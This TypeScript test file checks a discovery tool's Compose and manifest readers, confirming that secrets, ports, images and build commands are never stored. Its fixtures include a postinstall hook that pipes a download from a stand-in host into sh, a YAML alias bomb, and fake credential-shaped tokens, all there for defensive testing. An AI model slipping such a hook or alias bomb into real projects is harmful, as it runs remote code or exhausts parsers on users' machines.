import { readFileSync, readdirSync } from 'node:fs';
import { join, relative, sep } from 'node:path';
import { describe, expect, it } from 'vitest';
import { composeProvider, knownImage, manifestProvider, memoryReader, parseSnapshot, PROVIDERS, readCompose, snapshotText, type Fact, type Snapshot } from '../../src/discovery';
import { composeServices } from '../../src/checks';
// Every run here is run twice more through one frozen parse cache, once with tokens, and must give the same snapshot.
import { runTwice as run, stateOf, watched } from './support';

const COMPOSE = [
  'services:',
  '  orders-api:',
  '    image: registry.internal:5000/shop/orders:1.4.2',
  '    ports:',
  '      - "8443:8443"',
  '      - 127.0.0.1:9229:9229',
  '    environment:',
  '      DATABASE_URL: postgres://orders:hunter2-db-password@db:5432/orders',
  '      STRIPE_API_KEY: sk_' + 'live_4eC39HqLyjWDarjtT1zdp7dc',
  '      ORDERS_TOPIC: ${ORDERS_TOPIC:-orders-placed}',
  '    env_file: .env.production',
  '    volumes: ["/Users/someone/shop/data:/data"]',
  '    command: ["--token", "ghp_16C7e42F292c6912E7710c838347Ae178B4a"]',
  '    depends_on: [db, cache, events, audit]',
  '  db:',
  '    image: postgres:16',
  '    environment:',
  '      - POSTGRES_PASSWORD=hunter2-db-password',
  '  cache:',
  '    image: redis:7-alpine',
  '  events:',
  '    image: confluentinc/cp-kafka@sha256:0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef',
  '  mailer:',
  '    build: ./mailer',
  '    depends_on:',
  '      db:',
  '        condition: service_healthy',
  '',
].join('\n');

const NEVER_KEPT = /hunter2|sk_live|ghp_|8443|9229|5432|registry\.internal|1\.4\.2|7-alpine|sha256:|\.env|\/Users\/|\/data|service_healthy|orders-placed|DATABASE_URL|STRIPE|POSTGRES_PASSWORD|--token|\.\/mailer/;
const fact = (snapshot: Snapshot, name: string): Fact => snapshot.facts.find((entry) => entry.name === name)!;

describe('the Compose provider', () => {
  it('reads services, what they depend on, and nothing else of the file', async () => {
    const snapshot = await run(memoryReader({ 'docker-compose.yml': COMPOSE }), [composeProvider]);
    expect(snapshot.providers).toEqual([{ id: 'compose', version: 1 }]);
    expect(snapshot.units).toEqual([{ path: 'docker-compose.yml', provider: 'compose', state: 'scanned' }]);
    expect(snapshot.facts.map((entry) => [entry.name, entry.kind, entry.origin]).sort()).toEqual([
      ['cache', 'store', 'inferred'],
      ['db', 'store', 'inferred'],
      ['events', 'broker', 'inferred'],
      ['mailer', 'application', 'found'],
      ['orders-api', 'application', 'found'],
    ]);
    expect(fact(snapshot, 'orders-api')).toEqual({ id: expect.stringMatching(/^f_/), kind: 'application', name: 'orders-api', origin: 'found', resolution: 'resolved', by: 'compose', refs: [{ path: 'docker-compose.yml', line: 2, symbol: 'orders-api' }] });
    // What kind of thing a service is comes from a short list of well-known images, and says so.
    expect(fact(snapshot, 'db')).toMatchObject({ attrs: { technology: 'PostgreSQL' }, why: 'Declared as a service whose image is a PostgreSQL image.', refs: [{ path: 'docker-compose.yml', line: 15, symbol: 'db' }] });
    // Redis is a store unless something says how it is used, and an image does not say.
    expect(fact(snapshot, 'cache')).toMatchObject({ kind: 'store', attrs: { technology: 'Redis' } });
    // What carries topics is a broker, never a channel: no topic or queue is named in a Compose file.
    expect(fact(snapshot, 'events')).toMatchObject({ kind: 'broker', attrs: { technology: 'Kafka' }, why: 'Declared as a service whose image is a Kafka image.' });
    expect(snapshot.facts.some((entry) => entry.kind === 'channel')).toBe(false);
    const name = new Map(snapshot.facts.map((entry) => [entry.id, entry.name]));
    expect(snapshot.links.map((link) => [name.get(link.from), link.kind, typeof link.to === 'string' ? name.get(link.to) : link.to, link.origin, link.resolution]).sort()).toEqual(
      [
        ['mailer', 'depends', 'db', 'found', 'resolved'],
        ['orders-api', 'depends', 'cache', 'found', 'resolved'],
        ['orders-api', 'depends', 'db', 'found', 'resolved'],
        ['orders-api', 'depends', 'events', 'found', 'resolved'],
        // Asked for and not declared in this file: the name it asks for, unresolved.
        ['orders-api', 'depends', { unresolved: 'audit' }, 'found', 'unresolved'],
      ].sort(),
    );
  });

  it('never stores an environment value, a port, an image, a volume or a command', async () => {
    const snapshot = await run(memoryReader({ 'docker-compose.yml': COMPOSE }), [composeProvider]);
    const text = snapshotText(snapshot);
    expect(text).not.toMatch(NEVER_KEPT);
    for (const entry of snapshot.facts) expect(Object.keys(entry.attrs ?? {}).every((key) => key === 'technology')).toBe(true);
    expect(parseSnapshot(JSON.parse(text)).ok).toBe(true);
  });

  it('does not keep a service whose name is not a name, and says the file is not fully accounted for', async () => {
    const odd = ['services:', '  "db password=hunter2":', '    image: postgres', '  AKIAIOSFODNN7EXAMPLE:', '    image: redis', '  web:', '    depends_on: ["db password=hunter2", "${BACKEND}"]', ''].join('\n');
    const snapshot = await run(memoryReader({ 'compose.yaml': odd }), [composeProvider]);
    expect(snapshot.facts.map((entry) => entry.name)).toEqual(['web']);
    expect(snapshot.links).toEqual([]);
    // Two services and one dependency that names nothing kept. The dependency on the service whose
    // name was not kept is on something the file does declare: not counted again, and never unresolved.
    expect(snapshot.units).toEqual([{ path: 'compose.yaml', provider: 'compose', state: 'unresolved', reason: '3 names were not kept.' }]);
    expect(snapshotText(snapshot)).not.toMatch(/hunter2|AKIA|BACKEND/);
  });

  it('says a file is not one it understands rather than failing', async () => {
    const snapshot = await run(memoryReader({ 'compose.yml': '{ broken', 'deploy/docker-compose.dev.yaml': 'version: "3"\n', 'a/b/compose.yml': 'services:\n  web: {}\n' }), [composeProvider]);
    expect(snapshot.units).toEqual([
      { path: 'a/b/compose.yml', provider: 'compose', state: 'scanned' },
      { path: 'compose.yml', provider: 'compose', state: 'unsupported', reason: 'Not read as a Compose file.' },
      { path: 'deploy/docker-compose.dev.yaml', provider: 'compose', state: 'unsupported', reason: 'Not read as a Compose file.' },
    ]);
    expect(snapshot.facts.map((entry) => entry.name)).toEqual(['web']);
  });

  it('keeps two files that declare the same service as two facts', async () => {
    const snapshot = await run(memoryReader({ 'docker-compose.yml': 'services:\n  db:\n    image: postgres\n', 'deploy/compose.yml': 'services:\n  db:\n    image: mysql\n' }), [composeProvider]);
    expect(snapshot.facts.map((entry) => [entry.refs[0]!.path, entry.attrs?.technology]).sort()).toEqual([
      ['deploy/compose.yml', 'MySQL'],
      ['docker-compose.yml', 'PostgreSQL'],
    ]);
  });

  it('marks every Compose file past its limit as unread, never as not there', async () => {
    const files = Object.fromEntries(Array.from({ length: 14 }, (_unused, index) => [`s${String(index).padStart(2, '0')}/compose.yml`, `services:\n  svc${index}: {}\n`]));
    const reader = watched(files);
    const snapshot = await run(reader, [composeProvider]);
    expect(reader.reads).toHaveLength(12);
    expect(snapshot.units.filter((unit) => unit.state === 'scanned')).toHaveLength(12);
    // Said by the run, from the provider's limit: the provider never sees a file past it.
    expect(snapshot.units.filter((unit) => unit.state === 'skipped').map((unit) => [unit.path, unit.reason])).toEqual([
      ['s12/compose.yml', 'Past the limit of 12 files this reader reads in one run.'],
      ['s13/compose.yml', 'Past the limit of 12 files this reader reads in one run.'],
    ]);
  });

  it('is the one reading of the format: the check reads services exactly as it did', () => {
    expect(composeServices(COMPOSE)).toEqual(readCompose(COMPOSE)!.map(({ name, dependsOn }) => ({ name, dependsOn })));
    expect(composeServices(COMPOSE)![0]).toEqual({ name: 'orders-api', dependsOn: ['db', 'cache', 'events', 'audit'] });
    expect(Object.keys(composeServices(COMPOSE)![0]!)).toEqual(['name', 'dependsOn']);
    for (const not of ['services: [1, 2]', 'not: compose', 'a: [unclosed', '']) expect(readCompose(not)).toBeNull();
    // An alias bomb is refused by the parser's cap, not expanded.
    const bomb = ['a: &a [x, x, x, x, x, x, x, x, x]', 'b: &b [*a, *a, *a, *a, *a, *a, *a, *a, *a]', 'c: &c [*b, *b, *b, *b, *b, *b, *b, *b, *b]', 'services:', '  web:', '    depends_on: [*c, *c, *c, *c, *c, *c, *c, *c, *c]', ''].join('\n');
    expect(readCompose(bomb)).toBeNull();
  });

  it('names a product only from its own list', () => {
    expect(knownImage('postgres')).toEqual({ kind: 'store', technology: 'PostgreSQL' });
    expect(knownImage('docker.io/library/Postgres:16.2')).toEqual({ kind: 'store', technology: 'PostgreSQL' });
    expect(knownImage('bitnami/kafka:latest')).toEqual({ kind: 'broker', technology: 'Kafka' });
    expect(knownImage('rabbitmq:3-management')).toEqual({ kind: 'broker', technology: 'RabbitMQ' });
    expect(knownImage('nats')).toEqual({ kind: 'broker', technology: 'NATS' });
    expect(knownImage('redis:7')).toEqual({ kind: 'store', technology: 'Redis' });
    expect(knownImage('shop/orders')).toBeUndefined();
    expect(knownImage('constructor')).toBeUndefined();
    expect(knownImage(undefined)).toBeUndefined();
  });
});

describe('the manifest provider', () => {
  const FILES = {
    'pom.xml': '<project xmlns="http://maven.apache.org/POM/4.0.0"><modules><module>orders</module></modules></project>',
    'orders/pom.xml': '<project><artifactId>orders</artifactId></project>',
    'web/package.json': '{ "name": "@shop/web", "scripts": { "postinstall": "curl https://example.invalid | sh" } }',
    'web/node_modules/left-pad/package.json': '{ "name": "left-pad" }',
    'tools/build.gradle.kts': 'plugins { id("java") }',
    'tools/settings.gradle.kts': 'rootProject.name = "tools"',
    'gateway/go.mod': 'module example.com/shop/gateway\n\ngo 1.22\n',
    'worker/Cargo.toml': '[package]\nname = "worker"\n',
    'api/openapi.yaml': 'openapi: 3.1.0\ninfo:\n  title: Shop\n',
    'stray/package.json': 'not json at all',
    'target/classes/pom.xml': '<project/>',
    'docs/readme.md': '# Shop',
  };

  it('records what kinds of project there are, a module for each folder that holds one', async () => {
    const reader = watched(FILES);
    const snapshot = await run(reader, [manifestProvider]);
    expect(snapshot.facts.map((entry) => [entry.name, entry.attrs?.project, entry.refs.map((ref) => ref.path)]).sort()).toEqual([
      ['Shop', 'maven', ['pom.xml']],
      ['api', 'openapi', ['api/openapi.yaml']],
      ['gateway', 'go', ['gateway/go.mod']],
      ['orders', 'maven', ['orders/pom.xml']],
      ['tools', 'gradle', ['tools/build.gradle.kts', 'tools/settings.gradle.kts']],
      ['web', 'node', ['web/package.json']],
      ['worker', 'rust', ['worker/Cargo.toml']],
    ]);
    for (const entry of snapshot.facts) expect(entry).toMatchObject({ kind: 'module', origin: 'found', resolution: 'resolved', by: 'manifest' });
    // A module of a multi-module build is within the build it is a module of.
    // The module at the top has no folder to be named for: it is called what the person calls the source.
    expect(fact(snapshot, 'orders').within).toBe(fact(snapshot, 'Shop').id);
    expect(fact(snapshot, 'web').within).toBeUndefined();
    // What a build made or fetched is not a project of the source's own, and is never read.
    expect(reader.reads.some((path) => path.includes('node_modules') || path.startsWith('target/'))).toBe(false);
    expect(stateOf(snapshot, 'stray/package.json', 'manifest')).toBe('unsupported');
    expect(snapshot.links).toEqual([]);
  });

  it('reads a build file as text: nothing in it is kept, resolved or run', async () => {
    const snapshot = await run(memoryReader(FILES), [manifestProvider]);
    const text = snapshotText(snapshot);
    expect(text).not.toMatch(/curl|example\.invalid|@shop\/web|left-pad|artifactId|rootProject|example\.com|3\.1\.0/);
  });

  it('does not name a module for a folder whose name is not a name', async () => {
    const snapshot = await run(memoryReader({ 'my secret project/pom.xml': '<project/>', 'ok/pom.xml': '<project/>' }), [manifestProvider]);
    expect(snapshot.facts.map((entry) => entry.name)).toEqual(['ok']);
    expect(snapshot.units.find((unit) => unit.path === 'my secret project/pom.xml')).toMatchObject({ state: 'unresolved', reason: 'The name of its folder was not kept.' });
  });

  it('calls the top module what the person calls the source, and never a word of its own', async () => {
    const named = await run(memoryReader({ 'pom.xml': '<project/>' }), [manifestProvider], { source: { id: 'src_shop', name: 'Shop platform (EU)' } });
    expect(named.facts.map((entry) => entry.name)).toEqual(['Shop platform (EU)']);
    expect(parseSnapshot(JSON.parse(snapshotText(named))).ok).toBe(true);
    // A display name is the one fact name with a space in it, and only as this source's own name.
    const elsewhere = JSON.parse(snapshotText(named));
    elsewhere.source.name = 'Another name';
    expect(parseSnapshot(elsewhere).ok).toBe(false);
    // What cannot be seen in the name is taken out of it; nothing is made up in its place.
    const hidden = await run(memoryReader({ 'pom.xml': '<project/>' }), [manifestProvider], { source: { id: 'src_shop', name: 'Shop\u202emrof' } });
    expect(hidden.facts.map((entry) => entry.name)).toEqual(['Shopmrof']);
    expect(snapshotText(hidden)).not.toContain('root');
  });

  it('runs beside the Compose provider, in id order, each accounting for its own files', async () => {
    expect(PROVIDERS.map((provider) => provider.id)).toEqual(['asyncapi', 'compose', 'manifest', 'openapi', 'spring']);
    const snapshot = await run(memoryReader({ ...FILES, 'docker-compose.yml': COMPOSE }), PROVIDERS);
    expect(snapshot.providers).toEqual([{ id: 'asyncapi', version: 1 }, { id: 'compose', version: 1 }, { id: 'manifest', version: 1 }, { id: 'openapi', version: 1 }, { id: 'spring', version: 2 }]);
    // The Spring Boot reader reads the Maven and Gradle build files too, for the modules they declare.
    expect(new Set(snapshot.units.map((unit) => unit.provider))).toEqual(new Set(['compose', 'manifest', 'openapi', 'spring']));
    expect(snapshot.units.filter((unit) => unit.provider === 'spring').map((unit) => unit.path)).toEqual(['orders/pom.xml', 'pom.xml', 'tools/build.gradle.kts', 'tools/settings.gradle.kts']);
    expect(new Set(snapshot.facts.map((entry) => entry.by))).toEqual(new Set(['compose', 'manifest', 'openapi', 'spring']));
    // The modules the root POM lists, said by the reader that read the list: beside the folders the manifest reader found.
    expect(snapshot.facts.filter((entry) => entry.by === 'spring').map((entry) => [entry.kind, entry.name, entry.attrs?.project]).sort()).toEqual([['module', 'Shop', 'maven'], ['module', 'orders', 'maven']]);
    expect(snapshotText(snapshot)).not.toMatch(NEVER_KEPT);
    expect(parseSnapshot(JSON.parse(snapshotText(snapshot))).ok).toBe(true);
  });
});

/**
 * A provider cannot hand the run a string from a file as a name or as a sentence without a cast:
 * the types ask for one a sanitizer or `because` made. So the providers that ship make none.
 */
describe('the providers that ship', () => {
  const dir = join(import.meta.dirname, '..', '..', 'src', 'discovery', 'providers');
  // Each reader's file, and the files of the readers it is made of (`spring/`).
  const sources = readdirSync(dir, { recursive: true, withFileTypes: true })
    .filter((entry) => entry.isFile())
    .map((entry) => [relative(dir, join(entry.parentPath, entry.name)).split(sep).join('/'), readFileSync(join(entry.parentPath, entry.name), 'utf8')] as const);

  it('are read', () => {
    expect(sources.map(([name]) => name).sort()).toEqual(['asyncapi.ts', 'compose.ts', 'data.ts', 'index.ts', 'manifest.ts', 'openapi.ts', 'specs.ts', 'spring.ts', 'spring/build.ts', 'spring/config.ts', 'spring/javaDeclarations.ts', 'spring/javaTokens.ts', 'spring/model.ts']);
  });

  it.each(sources)('%s casts nothing to a kept name or a sentence, and makes no sentence of its own', (_name, text) => {
    expect(text).not.toMatch(/\bas\s+(Kept|Said|never|any|unknown)\b/);
    expect(text).not.toMatch(/checkedSentence|@ts-|<Kept>|<Said>/);
    // Every sentence is the run's `because`, by the key of one the reader declared.
    for (const line of text.split('\n').filter((entry) => /\b(reason|why):/.test(entry) && !entry.trim().startsWith('*') && !entry.trim().startsWith('//'))) expect(line, line.trim()).toMatch(/because\(/);
  });
});
